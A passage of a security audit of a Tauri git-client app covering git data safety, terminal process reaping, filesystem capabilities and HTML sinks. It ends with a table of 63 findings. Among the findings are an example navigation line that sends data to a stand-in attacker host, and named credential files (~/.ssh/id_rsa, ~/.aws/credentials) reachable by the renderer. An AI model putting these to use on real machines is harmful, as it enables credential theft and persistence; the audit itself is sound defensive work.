| R8 | MEDIUM | `merge_squash` (`git_service.rs:1742-1807`) calls `repo.merge(...)` at `:1768` (which writes `MERGE_HEAD`/`MERGE_MSG`/`MERGE_MODE`/`ORIG_HEAD`) and on conflict returns at `:1775-1784` **without `write_merge_state` and without `cleanup_state`** — so a native **merge** state is left behind and resolving + committing yields a **2-parent merge commit, not a squash**. The success path (`:1787-1797`) is correct. |
| R10 | LOW | `write_merge_state` overwrites libgit2's own `MERGE_MSG` and loses the `#Conflicts:` list; libgit2's `git_merge__setup` (`merge.c:2838-2857`) already writes ORIG_HEAD/MERGE_HEAD/MERGE_MODE/MERGE_MSG, so the function is largely redundant. FF path and `replay_history`/`amend_commit` write no `ORIG_HEAD` (reflog-only recovery). |

#### GIT-3 — force-discard checkout — `VERIFIED_FIXED`

`checkout_commit` (`git_service.rs:4435-4449`) calls `ensure_worktree_clean`, then `checkout_tree(&obj, Some(&mut CheckoutBuilder::new().safe()))`, and `set_head_detached(oid)` **only after** a successful checkout. There is **no** force/discard variant: the only `force()` checkouts in the file are `:841` (`discard_file`) and `:1544` (merge FF). `.safe()` was verified empirically to refuse untracked-overwrite (`1 conflict prevents checkout`, file preserved), modified tracked files, and staged changes, while leaving unrelated untracked files alone. Residual R7 (no `ensure_clean_state`) is a GIT-6 gap; `discard_file` is currently unreachable (`tauri.ts:202` `discardFile` has no caller).

#### GIT-4 — unmerged branch deletion — `PARTIALLY_FIXED`

The merged check is correct: `repo.graph_descendant_of(head, tip)` argument order was verified empirically (`graph_descendant_of(main, feature)=Ok(false)`, `graph_descendant_of(feature, main)=Ok(true)`). `delete_merged_branches` (`git_service.rs:4286-4297`) re-verifies each candidate and never forces. The UI cannot reach `force=true` (`tauri.ts:275` sends no `force`).

But **`git_service.rs:1471-1484` `_ => true` deletes unmerged branches without force when HEAD is unborn/orphan** (see §2.1 item 4) — reproduced: `main` with real commits deleted, `dangling commit 434dc3a…`. Separately, a branch merged into its configured upstream but not into HEAD is refused where real `git branch -d` deletes it with a warning (stricter, safe direction), and deleting the current branch is blocked by libgit2 returning `Err` (safe, opaque error).

#### GIT-5 — `drop_commit` content loss — `PARTIALLY_FIXED`

`drop_commit` (`git_service.rs:3855-3926`) has all six refusals (clean state `:3857`, clean worktree `:3858`, detached HEAD `:3863`, HEAD commit `:3879`, `ensure_ancestor` `:3884`, root `:3886`, merge target `:3891`) and then runs `git rebase --onto <parent> <commit_hash>` (`:3902-3904`) via `git_cmd` + `run_with_timeout(...,120,None)`, using `collect_unmerged_files` (`:2074-2080`) on error and `git rebase --abort` (`:3913-3915`) when there are none. Native rebase state is left and `rebase_continue/skip/abort` work; recoverability comes from git's own `ORIG_HEAD`/reflog.

But **a merge commit inside `target..HEAD` is not refused and history is silently flattened** — reproduced: history `c1 → c2 → c3 → M(merge side)`, drop `c2` → `git rebase --onto c1 c2` succeeds, `M` is dropped, the side commit is replayed linearly, and a merge's conflict resolution is re-derived as patches so content can diverge from the original merge. Recoverability is never verified or surfaced to the user. The abort-on-non-conflict path can also discard an in-flight rebase if `collect_unmerged_files` errors (e.g. stale `index.lock`) → `conflicts = []` → `git rebase --abort`.

#### GIT-6 — in-progress-operation guards — `PARTIALLY_FIXED`

`ensure_clean_state` is `repo.state()`, which was verified to detect `MERGE_HEAD` (Merge), `CHERRY_PICK_HEAD` (CherryPick), `REVERT_HEAD` (Revert), `rebase-merge/` and `rebase-apply/` — so there is no "Clean while a marker exists" hole. It is applied to merge ×3, cherry ×2, reword, drop, amend, revert. `ensure_worktree_clean` catches staged **and** unstaged tracked changes.

Gaps: it **excludes untracked and ignored files**, which is exactly what the FF force-checkout needs (R1); `checkout_commit` has **no** `ensure_clean_state` (a rebase stopped with a clean index can be left by `git_checkout_commit`, and the subsequent `git rebase --continue` completes **without** the abandoned commit); cherry-pick's conflict state is invisible so no guard can help (R2); and there is **no `index.lock` handling** — a stale lock blocks `git commit --no-edit` and `git reset --hard HEAD` with `fatal: Unable to create '…/.git/index.lock': File exists` while `git status` still works, and the app only maps the string to `backend.hint.locked` (`error.rs:178`).

#### Cross-cutting git findings

| ID | Sev | Finding |
|---|---|---|
| R9 | MEDIUM | `run_with_timeout` (`:1355-1357`, `:1365-1371`) kills **only the direct child** — reproduced: `pgrep` shows an orphaned `sleep 30` after `kill -9` of the git process; no process-group kill, no git-state cleanup, no `index.lock` removal; `run_cli` (`:1430`) always passes `cancel_flag = None`; `git_cmd` sets no `GIT_EDITOR`, so `git rebase --continue` fails with `error: Terminal is dumb, but EDITOR unset` (only `run_cli_no_editor` `:4116-4127` sets it) |
| R11 | LOW | `drop_commit` abort-on-non-conflict can discard an in-flight rebase (see GIT-5) |
| R12 | LOW | `discard_file` (`:813-846`) is an ungated destructive path (`fs::remove_file` for untracked, `.path().force()` for tracked) behind a plain `spawn_blocking` (`git.rs:244`), although `op_manager.rs:148` defines `DiscardFile`; currently unreachable |
| — | — | `git_revert_commit` (`git_service.rs:4021-4067`) **is** correctly CLI-based (`run_cli(path, &["revert","--no-edit", hash], 120, "git revert")`), so real git writes `REVERT_HEAD` and `git_revert_continue`/`git_revert_abort` (`git.rs:898`, `:915`) work. However `git.rs:804-807` takes the `Ok(r)` branch with `!r.success` (a conflicted revert) and emits `git-op-done` plus an **info** notification — a **failed revert is reported as success**. |

**History rewriting (`replay_history` `:3680-3775`, `reword_commit` `:3780-3843`, `amend_commit` `:3932-4017`) is verified sound:** all commits are created with `repo.commit(None, …)` (no ref) and the branch is moved **once** at the end (`:3768` `repo.reference(..., true, "history rewritten by Git Switcher")` + `:3770` `set_head`/`set_head_detached`), so an interruption leaves the branch untouched; exactly **one** reflog entry is written; author, committer, **both timestamps**, trees and parent topology (including 2-parent merge commits with remapped parents) are preserved exactly; `amend_commit` preserves all parents so amending a merge does not flatten it. Residual: no `ORIG_HEAD` (reflog-only recovery); `reword_commit` has no worktree check (safe — trees identical, no checkout).

**Test coverage gaps in git data safety:** every cherry-pick path (clean/conflict/range), `merge_no_ff`, `merge_squash`, untracked-file clobber on FF, detached-HEAD FF, `delete_branch` on unborn HEAD / current branch / upstream-merged, `replay_history` atomicity + reflog + author/committer/date fidelity + merge-in-range, kill/timeout behaviour, `merge_continue`, `cherry_pick_continue/abort`, `checkout_commit` during an in-progress operation, and `.safe()` vs untracked files are **not covered by any test**. `merge_conflict_is_preserved_and_abort_restores` (`git_service.rs:5102-5140`) asserts `!result.success`, `conflicts` contains `f.txt`, `MERGE_HEAD` exists and `index.has_conflicts()` — it **never asserts that the worktree contains conflict markers**, so `P0_ACCEPTANCE_MATRIX.md:56` ("conflict marker file") overstates the test.

### 3.F Terminal process lifecycle (TERM-1/2/3)

#### TERM-1 — reaping on kill and natural exit — `PARTIALLY_FIXED`

**Kill path reaps correctly.** The handle is a raw `std::process::Child` (portable-pty 0.8.1 unix returns it unwrapped: `unix.rs:249`, `:296-303`), so `kill()` = SIGKILL to that pid and `wait()`/`try_wait()` = `waitpid` with std's status cache. `TerminalSession::kill` (`terminal.rs:99-116`) has **no early return before `wait()`** — both error branches only log. `try_reap` (`:122-132`) genuinely reaps via `waitpid(WNOHANG)`. Concurrent `wait`/`try_wait` on the same handle is provably safe (verified with a standalone `rustc 1.95.0` program: second `try_wait` and a later `wait` both return the cached status with no `ECHILD`, and post-reap `child.kill()` is `Ok(())` while `kill(pid,0) == ESRCH` — std short-circuits, so it can never SIGKILL a recycled pid). `mark_exited`'s detached retry thread shares `child: Mutex` with `kill()`, so both are serialized and poison-tolerant.

**But natural exits leave permanent zombies.** `mark_exited` (`:358-383`) **removes the session from the entry** (`entry.session.take()`, `:365`) and, if `try_reap()` is false, hands it to a detached thread that polls for `600 × 100 ms` = 60 s (`:367-375`) and then drops the `Arc`. After that give-up there is **no path that can ever wait or kill that child again**: `close()` (`:344-346`) and `kill_all()` (`:326-328`) only act on `entry.session`, which is now `None`, and `std::process::Child`'s `Drop` does not reap.
**Reproduced:** in a tab, `exec sleep 300 </dev/null >/dev/null 2>&1` — the shell is replaced by `sleep` holding no tty fds, the master read returns EOF immediately, the reader breaks, `mark_exited` fires, `try_wait` is `Ok(None)`, 60 s of polling, give-up. The tab shows "exited", `sleep` keeps running, and on exit nobody calls `wait()` → **zombie for the app's lifetime**. Any program that closes or redirects all three tty fds and keeps running hits this (`nohup`, a daemonizing build step, `setsid` wrappers). Second variant: `Err(_) => break` (`:835`) treats **any** read error (EINTR/EAGAIN) as EOF, tearing a live session down into the same unreapable state.
Also: `try_reap` maps `Err` to `true` (`:127-130`), so a reap failure is reported as success and never retried.

#### TERM-2 — no global mutex held during blocking PTY I/O — `PARTIALLY_FIXED`

**`write` and `resize` are correct.** `write` (`terminal.rs:283-300`) confines the `entries` guard to the block at `:286-290` (Arc + clock cloned out), then takes `session.writer.lock()` + `write_all` + `flush` (`:291-297`). `resize` (`:302-320`) is identical. The reader thread (`:831-858`) owns a cloned fd and takes neither `entries` nor the writer/master mutexes, so it cannot deadlock with `write`/`resize`. The per-session writer lock **is** held across the blocking `write_all`+`flush`, but it is a different mutex from `resize` and the reader.

**Violations:**
1. `close` (`:338-347`) and `kill_all` (`:324-331`) hold the global `entries` mutex across `session.kill()` — a full `refresh_processes(ProcessesToUpdate::All)` (`:561`) plus an unbounded `wait()` (`:112`). `reap_idle` (`:402-425`) holds it across **one full process-table refresh per idle entry** (`:416`) plus the kills. Every other terminal command stalls for that duration.
2. `terminal_write` (`:987-994`) and `terminal_resize` (`:996-1004`) are `pub async fn` whose bodies are 100 % blocking, with **no `spawn_blocking` anywhere in the terminal path** — Tauri dispatches async commands onto tokio workers (the code says so itself at `:1017-1021`). A blocked `write_all` (paste a large blob into a tab whose program isn't reading, or an XOFF'd tty) **pins a tokio worker**; N such tabs freeze the whole runtime, including `terminal_open`, `terminal_list`, `terminal_close` and the 30 s idle reaper (`lib.rs:307-325`).

#### TERM-3 — all processes and descendants terminated on exit — `PARTIALLY_FIXED`

`kill_process_tree` (`terminal.rs:553-572`) enumerates via `descendants_of` (`:536-548`, a correct explicit-stack walk over `process.parent() == Some(current)`) **before** signalling, so killing the parent first cannot hide children, and a child reparented *during* the kill loop is still killed from the snapshot.

**Failures:**
- **Reparented-to-init descendants are missed.** portable-pty makes the shell a **session leader** (`portable-pty-0.8.1/src/unix.rs:220` `libc::setsid()`), and `nohup … &`, `ssh -f`, `tmux`, `docker`, `brew services` all reparent → they survive `close()`/`kill_all()`. A survivor holds the pty **slave** fd open, so the reader thread never leaves `read()` → thread leak, and `mark_exited` never fires.
- **No process-group kill**, even though `setsid()` guarantees a pgid — `killpg(pgid, SIGKILL)` would cover the foreground group and be immune to intra-group reparenting.
- **TOCTOU**: a descendant that forks between the snapshot (`:561`) and the signal loop (`:564-571`) leaves a new child un-killed.
- **`System::new()` failure returns early** (`:556-559`): only the direct child is killed; descendants survive silently.
- **PID reuse is unvalidated.** `kill_process_tree` compares nothing — no `start_time()`, no ownership check, no check that the pid is still our child. sysinfo 0.40.5 on macOS is a thin wrapper: `unix/apple/macos/process.rs:141-144` `kill_with` → `kill(self.pid.0, c_signal) == 0`, `unix/apple/system.rs:40` `Signal::Kill => libc::SIGKILL`. Combined with the `reap_idle` defect below, this is a live hazard.
- **`reap_idle` defect (HIGH).** `reap_idle` (`:411-424`) calls `session.kill()` but never `take()`s the session and never sets `meta.exited`. The entry keeps `session: Some(Arc<…>)` with a **stale pid** and an already-reaped child, so every later `kill()` on that entry (next reaper tick 30 s later, `close()`, `kill_all()`) re-runs `kill_process_tree(stale_pid)` with no validation. Once the OS recycles that pid (macOS wraps pids, so this happens in a long-lived app), **an unrelated process and its entire descendant tree are SIGKILLed.** `meta.exited` also stays `false`, so `terminal_list` and `usage_snapshot` (`:448`) report a live session with a dead pid and `write`/`resize` still succeed against a pty with no readers.
- **`RunEvent::Exit` is the only hook** (`lib.rs:572-583`). A **panic on the main thread** or a hard crash (SIGSEGV/SIGKILL/`abort`) skips it entirely → every shell and foreground job is orphaned and reparented to launchd. There is no `panic::set_hook` and no signal handler.
- `kill_all` runs synchronously on the main thread during exit with N × (`refresh_processes(All)` + SIGKILL + **unbounded** `wait()`) → a visible multi-hundred-ms to multi-second quit delay with ~10 tabs, and a theoretical quit hang.
- SIGKILL is sent with no SIGTERM grace → foreground jobs (vim, ssh, builds) lose state.

**Tests do not test what they claim.** `kill_all_terminates_and_reaps_the_shell_process` (`terminal.rs:1092-1121`) *does* assert the process is gone (polls 40 × 50 ms with a fresh `System` + `refresh_processes(All, true)` and asserts `system.process(pid).is_none()`, `:1111-1120`), and it is a genuine no-zombie proof for the direct shell because sysinfo keeps zombies in the map (`proc_listallpids`, `macos/process.rs:880-887`; `check_if_pid_is_alive(pid, false)` returns `true` unconditionally on that path, `:398-404`) — verified with a Python check that a zombie's pid still answers `os.kill(z, 0)` and disappears only after `waitpid`. **But:** no test ever spawns a **descendant**, so the tree kill is completely untested; the test silently `return`s when `openpty` is unavailable (`:1099-1102`), so the suite can pass vacuously; `kill_all_reaps_every_session` (`:1082-1090`) only asserts `manager.list().is_empty()`; all three `reap_idle_*` tests (`:1286-1326`) build entries via `manager_with` (`:1136-1149`) which pushes `session: None`, so the live-session kill branch (`:411-424`) and `mark_exited`'s reap + detached-thread path (`:365-377`) are **never executed**; and nothing covers `close()`, the stale-pid double kill, a reparented/setsid'd descendant, the 60 s give-up zombie, or "write does not hold the entries lock".

### 3.G SEC-5 (capabilities) and SEC-6 (unsafe HTML)

#### SEC-5 — `PARTIALLY_FIXED`

`src-tauri/capabilities/default.json` is the only capability file. `shell:allow-execute` is **absent** (verified removed) and `shell:allow-spawn` is also absent; `shell:default` in tauri-plugin-shell 2.3.5 is exactly `["allow-open"]`, so the explicit `shell:allow-open` is redundant. `open` is regex-gated to `^((mailto:\w+)|(tel:\w+)|(https?://\w+)).+` (`tauri-plugin-shell-2.3.5/src/scope.rs:207-231`, `src/lib.rs:147-165`) and `with` is a closed `Program` enum (`src/open.rs:14-37`), so no arbitrary program launch. **Consequence (functional regression):** `ProjectCard.tsx:170-177` / `ProjectList.tsx:98-99` `await open(project.path)` can never pass for a filesystem path and silently falls back to `navigator.clipboard.writeText(project.path)` — the "open path" affordance no longer opens anything.

The plugin **is** still registered (`lib.rs:67`) and its handler still exposes `execute`, `spawn`, `stdin_write`, `kill`, `open` (`tauri-plugin-shell-2.3.5/src/lib.rs:106-112`); the ACL is the only gate, so a future capability edit silently re-opens RCE.

**Filesystem is the real problem.** `fs:default` (= `create-app-specific-dirs`, `read-app-specific-dirs-recursive`, `deny-default`) is augmented with `fs:allow-read-text-file` **and** `fs:allow-write-text-file` over a scope containing `$DESKTOP/**`, `$DOCUMENT/**`, `$DOWNLOAD/**`, `$HOME/**`, `$APPDATA/**`. With no prompt, the webview can **read** `~/.ssh/id_rsa`, `~/.ssh/config`, `~/.aws/credentials`, `~/.netrc`, `~/.npmrc`, `~/.docker/config.json`, `~/.kube/config`, `~/.gitconfig` and the app's own `~/Library/Application Support/git-switcher/settings.json`, and can **write** any text file under `$HOME` — `~/.zshrc`, `~/.bash_profile`, `~/.config/…`, `~/Library/LaunchAgents/*.plist` → arbitrary code execution and persistence from any renderer compromise. The app's SQLite DB lives under `$APPDATA` (`lib.rs:34-38`, `db/schema.rs:33`) and in degraded mode holds **plaintext git credentials** (`secret TEXT NOT NULL`, `db/schema.rs:313`; `commands/credentials.rs:60-63`) — and per §2.1 item 1, degraded mode is the *only* mode.

**Worse:** `commands::read_file_text` (`projects.rs:856-860`) is `std::fs::read_to_string(&path)` with **no validation and no scope**, registered at `lib.rs:372` — the renderer can read **any** file on disk, bypassing the fs ACL entirely. Related: `ConflictResolver.tsx:120-122` `joinRepoPath` does no traversal/symlink check, and `handleApply` (`:197`) writes via `writeTextFile(joinRepoPath(path, preview.file), content)` where `preview.file` comes from `git diff --name-only --diff-filter=U` — a crafted repo whose conflicted entry is a **symlink** to `~/.zshrc` makes the "apply resolution" click overwrite that file (`std::fs::write` follows symlinks), inside the `$HOME/**` write scope.

**CSP** (`tauri.conf.json:40`): `default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' ipc: http://ipc.localhost; img-src 'self' data:; font-src 'self'`. **`unsafe-eval` is absent**; `unsafe-inline` appears only in `style-src`, which is required because xterm injects un-nonced `<style>` elements at runtime (`src/lib/indexHtml.test.ts:6`, `src/styles/boot-shell.css:7`) and does not weaken script execution. `connect-src` blocks remote fetch/XHR/beacon/WebSocket — the main reason SEC-6's residual risk is low. Gaps: **no `form-action`** (it does not fall back to `default-src`) and **no navigation restriction** (WebKit ignores `navigate-to`), so `window.location = "https://attacker/?data"` or a clicked link / OSC-8 terminal link can carry data out.

#### SEC-6 — `VERIFIED_FIXED`

Exactly **three** production HTML sinks exist, all in `src/components/DiffViewer.tsx` (`:191`, `:202`, `:242`); no `eval`, `new Function`, `document.write`, `insertAdjacentHTML` or `createContextualFragment` anywhere; no `href={...}`/`src={...}` in any production component. `escapeHtml` (`src/lib/syntaxHighlight.ts:6-13`) escapes `&`→`&amp;`, `<`→`&lt;`, `>`→`&gt;`, `"`→`&quot;`, `'`→`&#39;` with `&` first — correct and complete for text and attribute contexts. `highlightLine` (`:211-223`) **escapes first** then inserts `<span class="syn-*">`, and returns `escapeHtml(line)` for unknown languages. Unified rows (`:191`, `:202`) go through `rowHtml` → `highlightLine`; split rows use `escapeHtml(stripped)` for `row.type === "header"` (`:237`) and `rowHtml(...)` otherwise, with `prefix` a literal `"+ "`/`"- "`/`"  "` (`:236-238`). No other field is interpolated — file path (`:783-794`), file tree (`:977-1034`) and `error` (`:1043`) are text nodes; commit message and author never reach the sinks. `MarkdownViewer.tsx` emits only `<code>`/`<strong>` and string slices with no link rendering, so a repo README cannot inject HTML. Terminal output flows through `view.term.write(bytes)` (`useTerminal.ts:169`) with no `linkHandler`, no `windowOptions`, no `allowProposedApi` (`:385-391`). Commit messages and branch names are React text nodes.

Residuals (none are live XSS): `src/lib/i18n.ts:153` still sets `interpolation: { escapeValue: false }` — safe today only because no `t()` result reaches a raw-HTML sink (verified by grep), but a global footgun for the next component; `highlightSearchMatchesWithCurrent`'s tag scan uses an unguarded `html.indexOf(">", i)` (`DiffViewer.tsx:17-102`); xterm v6's `OscLinkService` with `linkHandler: null` plus no CSP navigation restriction makes an OSC-8 hyperlink in terminal output clickable (requires a click, nothing auto-sent); and later regex passes in the highlighter can match inside an injected attribute, producing malformed-but-inert markup.

---

## 4. Every discovered bypass or residual risk

| # | Sev | Area | Finding | Evidence |
|---|---|---|---|---|
| 1 | **CRITICAL** | SEC-1/2 | keyring compiled with no platform store → mock; nothing reaches the macOS Keychain | `Cargo.toml:41`; `Cargo.lock:2372-2379`; `keyring-3.6.3/src/lib.rs:70-73`, `:279-280`; `mock.rs:205-233` |
| 2 | **CRITICAL** | SEC-2 | `migrate_llm_key` / `set_llm_api_key` **destroy** the LLM API key | `settings.rs:105-121` (same-`Entry` "verification"), `:216-229` (no verification) |
| 3 | **CRITICAL** | GIT-2 | `cherry_pick` / `cherry_pick_range` never apply anything; empty commit + `success: true`; conflict branch is dead code; no `CHERRY_PICK_HEAD` so `--continue`/`--abort` fail | `git_service.rs:1832`, `:1836`, `:1866`, `:1960`, `:1964`; `git2-0.18.3/src/repo.rs:3020-3039`; `libgit2 cherrypick.c:117-166` |
| 4 | **CRITICAL** | GIT-2/6 | FF merge force-checkouts over untracked files | `git_service.rs:1544` + `:3626-3631` |
| 5 | **CRITICAL** | GIT-1 | `terminal_open` / `terminal_write` give any renderer arbitrary shell execution with no confirmation | `terminal.rs:914-925`, `:987-994`; `lib.rs:559`, `:565` |
| 6 | **CRITICAL** | SEC-1 | Plaintext secret temp files never deleted; stale cache serves old tokens after rotation; deleted credentials leave token files on disk | `git_service.rs:1250-1278` (esp. `:1259-1261`, `:1275`); `commands/credentials.rs:82-101` |
| 7 | **HIGH** | GIT-4 | `delete_branch` deletes unmerged branches without `force` on unborn/orphan HEAD | `git_service.rs:1471-1484` |
| 8 | **HIGH** | GIT-5 | `drop_commit` flattens merge commits inside `target..HEAD` | `git_service.rs:3886-3904` |
| 9 | **HIGH** | GIT-2 | The app cannot complete its own conflicted merge — 1-parent commit, repo stuck in `state=Merge`, `git_merge_continue` unreachable from the UI | `git_service.rs:968-1008` (`:994`); `git.rs:1705`; `src/lib/tauri.ts:295`, `:299`; `ConflictResolver.tsx:210-216` |
| 10 | **HIGH** | SEC-4 | DNS rebinding TOCTOU — validation-time and connection-time DNS differ | `llm_service.rs:686-729` vs `:731-746` |
| 11 | **HIGH** | SEC-4 | `.no_proxy()` absent — inherited `HTTP_PROXY`/`HTTPS_PROXY`/`ALL_PROXY` bypass the blocklist and receive the Bearer key in cleartext for `http://` | `llm_service.rs:731-746`; `reqwest-0.12.28/src/async_impl/client.rs:309`, `:419-420`, `:1427-1429`; `hyper-util-0.1.20/src/client/proxy/matcher.rs:228-249` |
| 12 | **HIGH** | SEC-2 | Raw LLM key crosses IPC and is persisted as plaintext | `settings.rs:156-159`, `:161-200`, `:140-153`; `LlmSettings.tsx:36`, `:47-59`, `:114-119`, `:211` |
| 13 | **HIGH** | SEC-1 | Saving a git credential is impossible | `commands/credentials.rs:48-57` |
| 14 | **HIGH** | GIT-1 | `git_discard_file` deletes files with no backend gate | `git.rs:243-250`; `git_service.rs:813-831`; `GitOpsPanel.tsx:1129-1140` |
| 15 | **HIGH** | GIT-1 | `git_delete_remote_branch` and `git_apply_patch` have **no** confirmation at all | `git.rs:931-950`, `:1759-1764` |
| 16 | **HIGH** | GIT-1 | `push_all` / `push_ahead` / `sync_all` mutate every project with only a frontend modal | `git.rs:1417-1437`, `:1516-1537`, `:1599-1619`; `App.tsx:159-161`, `:1185` |
| 17 | **HIGH** | GIT-1 | `execute_task_workspace_plan` mutates N repos with no gate, no lock, no events | `task_workspaces.rs:447-657` |
| 18 | **HIGH** | GIT-1 | `toggle_hook` path traversal → arbitrary file rename | `git.rs:2483-2501` |
| 19 | **HIGH** | GIT-1 | `create_archive` arbitrary file overwrite | `git.rs:2393-2431` |
| 20 | **HIGH** | OPS-2 | 7 of 10 routed destructive commands ignore the cancel token and report `Cancelled` **after** mutating | `git.rs:438`, `:966`, `:1151`, `:1207`, `:1739`, `:1907`, `:2083`; `op_manager.rs:536-548` |
| 21 | **HIGH** | OPS-1 | `sync_project` leaks a stale `active_ops` entry and emits no terminal event on panic | `git.rs:1541-1597` (`:1578`, `:1580`) |
| 22 | **HIGH** | OPS-1 | 16 more commands emit `git-op-start` then `?`-return on panic → permanently stuck spinner | `git.rs:115, 284, 333, 374, 452, 505, 558, 606, 659, 698, 781, 1088, 1848, 1935, 1986, 2027` |
| 23 | **HIGH** | OPS-1 | Timeout path can hold the repo lock **permanently** (no reaper, no `Drop` backstop) | `op_manager.rs:509-530` |
| 24 | **HIGH** | TERM-1/3 | Permanent zombie + unkillable orphan after the 60 s give-up; `Err(_) => break` treats EINTR as EOF | `terminal.rs:358-383` (`:365`, `:367-375`), `:835` |
| 25 | **HIGH** | TERM-3 | Stale-pid re-kill loop → SIGKILL of an unrelated process tree | `terminal.rs:411-424` + `:553-572`; `sysinfo-0.40.5/src/unix/apple/macos/process.rs:141-144` |
| 26 | **HIGH** | TERM-3 | Reparented/setsid'd/newly-forked descendants survive `kill_all`; no process-group kill; no crash hook | `terminal.rs:536-572`; `lib.rs:572-583`; `portable-pty-0.8.1/src/unix.rs:220` |
| 27 | **HIGH** | TERM-2 | Blocking `write_all` on a tokio worker with no `spawn_blocking` | `terminal.rs:987-994`, `:291-297` |
| 28 | **HIGH** | SEC-5 | `fs:allow-read-text-file` + `fs:allow-write-text-file` over `$HOME/**`/`$APPDATA/**` → read `~/.ssh/id_rsa`, write `~/.zshrc`/LaunchAgents | `capabilities/default.json` |
| 29 | **HIGH** | SEC-5 | `read_file_text` unscoped arbitrary read, bypassing the fs ACL | `projects.rs:856-860`; `lib.rs:372` |
| 30 | **MEDIUM** | GIT-2 | `git_revert_commit` reports a **failed** (conflicted) revert as success | `git.rs:794-818` (`:804-807`) |
| 31 | **MEDIUM** | GIT-2 | `merge_squash` conflict leaves a native merge state → 2-parent commit instead of a squash | `git_service.rs:1768`, `:1775-1784` |
| 32 | **MEDIUM** | GIT-2 | FF merge while HEAD is detached creates `refs/heads/HEAD` | `git_service.rs:1536-1542` |
| 33 | **MEDIUM** | GIT-6 | `checkout_commit` has no `ensure_clean_state` | `git_service.rs:4435-4449` |
| 34 | **MEDIUM** | GIT | `run_with_timeout` kills only the direct child (orphaned grandchildren proven); no state cleanup, no `index.lock` removal, no `GIT_EDITOR` | `git_service.rs:1355-1357`, `:1365-1371`, `:1430`, `:4116-4127` |
| 35 | **MEDIUM** | OPS-2 | `cancel_git_op` always returns `Ok(())` | `git.rs:1623-1636` |
| 36 | **MEDIUM** | OPS-2 | Cancellation mis-classified as `{"type":"other","code":null}` | `git_service.rs:1357`; `error.rs:74-85`, `:194-208` |
| 37 | **MEDIUM** | OPS | Repo lock covers only 10 of ~57 mutating commands → concurrent mutation of the same repo | §3.C |
| 38 | **MEDIUM** | OPS | `list_active_ops` returns `TimedOut` entries as live while work is still running | `op_manager.rs:399-411`, `:521-528` |
| 39 | **MEDIUM** | GIT-1 | `git_clean_execute` shows a confirmation dialog with **no target list** (`targets: &[]`) even though `git_clean_preview` exists | `git.rs:1731-1743`; `commands/op_manager.rs build_confirm_body` |
| 40 | **MEDIUM** | GIT-1 | `save_gitignore` writes to an arbitrary directory (no `validate_repo_path`) | `git.rs:2216-2221` |
| 41 | **MEDIUM** | SEC-1 | World-readable DB and `settings.json` (`0644` in a `0755` dir, `umask 0022`) | `db/schema.rs:30-57` |
| 42 | **MEDIUM** | SEC-1 | Degraded mode silently claims success; UI cannot show a keychain badge (`GitCredentialView` exposes only `has_secret`) | `commands/credentials.rs:58-64`; `settings.rs:112`; `lib.rs:45-60`; `models/settings.rs:574-588` |
| 43 | **MEDIUM** | SEC-3/4 | `import_all_settings` orphans the local keychain flag and can enable `allow_local_network` + repoint `endpoint` with no confirmation | `projects.rs:787-793` |
| 44 | **MEDIUM** | SEC-4 | Renderer can flip `allow_local_network` and repoint `endpoint` with no confirmation | `settings.rs:161-175`, `:177-200` |
| 45 | **MEDIUM** | SEC-4 | `list_llm_models` exfiltrates the stored keychain key to a renderer-supplied public endpoint | `ai_review.rs:117-124` |
| 46 | **MEDIUM** | SEC-4 | `http://` to public hosts permitted → Bearer key in cleartext | `llm_service.rs:689-697`, `:765-772`, `:920` |
| 47 | **MEDIUM** | SEC-5 | `ConflictResolver` symlink/traversal write inside the `$HOME/**` scope | `ConflictResolver.tsx:120-122`, `:197` |
| 48 | **MEDIUM** | TERM-2 | Global `entries` mutex held across `kill()`+`wait()` in `close`/`kill_all` and across a full `refresh_processes(All)` per entry in `reap_idle` | `terminal.rs:324-331`, `:338-347`, `:402-425` |
| 49 | **MEDIUM** | TERM-3 | `kill_all` runs synchronously on the main thread during exit with unbounded `wait()` | `lib.rs:572-583` |
| 50 | **LOW-MEDIUM** | SEC-4 | Classifier gaps: v4 `240.0.0.0/4`, `192.0.0.0/24`, `198.18.0.0/15`, `192.88.99.0/24`; v6 NAT64 `64:ff9b::/96`, 6to4 `2002::/16`, Teredo `2001::/32`, `::a.b.c.d`, `fec0::/10` | `llm_service.rs:637-669` |
| 51 | **LOW** | GIT | `write_merge_state` clobbers libgit2's `MERGE_MSG`, losing `#Conflicts:`; no `ORIG_HEAD` on FF / `replay_history` / `amend_commit` | `git_service.rs:3649-3653`, `:1536-1542`, `:3768` |
| 52 | **LOW** | GIT-5 | `drop_commit` abort-on-non-conflict can discard an in-flight rebase when `collect_unmerged_files` errors | `git_service.rs:2074-2080`, `:3913-3915` |
| 53 | **LOW** | GIT-1 | `discard_file` is an ungated destructive path (currently unreachable) | `git_service.rs:813-846`; `git.rs:244`; `tauri.ts:202` |
| 54 | **LOW** | GIT-1 | Ticket targets are renderer-supplied and never validated against the repo; `hash_targets` uses non-cryptographic `DefaultHasher`; the whole ticket path is dead code | `commands/op_manager.rs:63-92`; `op_manager.rs:265-274`, `:377-397`; `git.rs:45` |
| 55 | **LOW** | SEC-1 | `GitCredential` derives `Serialize` with a live `secret` field and no `#[serde(skip)]`; no test guards it | `models/settings.rs:548-566` |
| 56 | **LOW** | SEC-2 | `get_llm_api_key` discloses the last 4 characters of the key | `settings.rs:239-267` |
| 57 | **LOW** | SEC-1 | `delete_git_credential` orphans the keychain entry and deletes the row anyway | `commands/credentials.rs:88-94` |
| 58 | **LOW** | SEC-3 | Export file written `0644` at a frontend-chosen path (no secrets, but project paths disclosed) | `projects.rs:771` |
| 59 | **LOW** | SEC-4 | Blocking `to_socket_addrs()` inside `async fn` with no timeout; untruncated attacker-controlled error bodies reach `AppError` | `llm_service.rs:710-718`, `:774-781`, `:927-933` |
| 60 | **LOW** | SEC-4 | `call_llm_api_streaming` has no validation of its own (no defence in depth) | `llm_service.rs:892-967` |
| 61 | **LOW** | SEC-6 | `i18n.ts:153` still sets `escapeValue: false`; unguarded `indexOf(">")` in the search highlighter; xterm OSC-8 clickable links with no CSP navigation restriction | `src/lib/i18n.ts:153`; `DiffViewer.tsx:17-102`; `useTerminal.ts:385-391` |
| 62 | **LOW** | SEC-5 | `ProjectCard`/`ProjectList` `open(project.path)` can never pass the open-scope regex → silently degrades to "copy path" | `ProjectCard.tsx:170-177`; `ProjectList.tsx:98-99` |
| 63 | **LOW** | TERM-1/3 | `try_reap` maps `Err` to `true`; `System::new()` failure returns early; no SIGTERM grace; `spawn_registered_session` inserts the session before spawning the reader thread | `terminal.rs:127-130`, `:556-559`, `:870-886` |
